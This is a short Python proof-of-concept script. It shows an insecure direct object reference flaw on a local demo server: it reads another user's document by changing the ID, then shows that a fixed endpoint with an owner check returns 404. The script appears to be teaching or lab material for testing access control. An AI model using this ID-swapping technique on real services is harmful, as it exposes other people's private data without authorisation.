#!/usr/bin/env python3
"""
POC: IDOR — access other users' documents by changing document ID.

Run the server first: uvicorn app:app --host 0.0.0.0 --port 3002
Then: python poc.py
"""

import requests

BASE = "http://127.0.0.1:3002"


def main():
    print("=== IDOR POC ===\n")

    # List users
    r = requests.get(f"{BASE}/users")
    r.raise_for_status()
    users = r.json()["users"]
    print("Users:", [u["username"] for u in users])

    # As Alice (user_id=1), fetch her own document via vulnerable endpoint — OK
    print("\n1. Alice (X-User-Id=1) fetches document 1 (her own) via VULNERABLE /documents/1:")
    r = requests.get(f"{BASE}/documents/1")
    r.raise_for_status()
    doc = r.json()
    print(f"   -> {doc['title']}: {doc['content'][:50]}...")

    # IDOR: As Alice (user_id=1), fetch Bob's document (id=2) via vulnerable endpoint
    print("\n2. IDOR: Alice fetches document 2 (Bob's) via VULNERABLE /documents/2 (no auth check):")
    r = requests.get(f"{BASE}/documents/2")
    r.raise_for_status()
    doc = r.json()
    print(f"   -> {doc['title']}: {doc['content']}  [OWNER_ID={doc['owner_id']}]")

    # Safe endpoint: same request with X-User-Id=1 should get 404 for document 2
    print("\n3. Safe endpoint: Alice (X-User-Id=1) requests document 2 (Bob's) via /documents/2/safe:")
    r = requests.get(f"{BASE}/documents/2/safe", headers={"X-User-Id": "1"})
    print(f"   -> Status: {r.status_code} (expected 404)")
    if r.status_code == 404:
        print("   -> Access correctly denied.")
    else:
        print(f"   -> Response: {r.json()}")

    # Safe endpoint: Bob (X-User-Id=2) can access his own document 2
    print("\n4. Safe endpoint: Bob (X-User-Id=2) requests document 2 (his own):")
    r = requests.get(f"{BASE}/documents/2/safe", headers={"X-User-Id": "2"})
    r.raise_for_status()
    doc = r.json()
    print(f"   -> {doc['title']}: {doc['content']}")

    print("\n=== POC done ===")


if __name__ == "__main__":
    main()
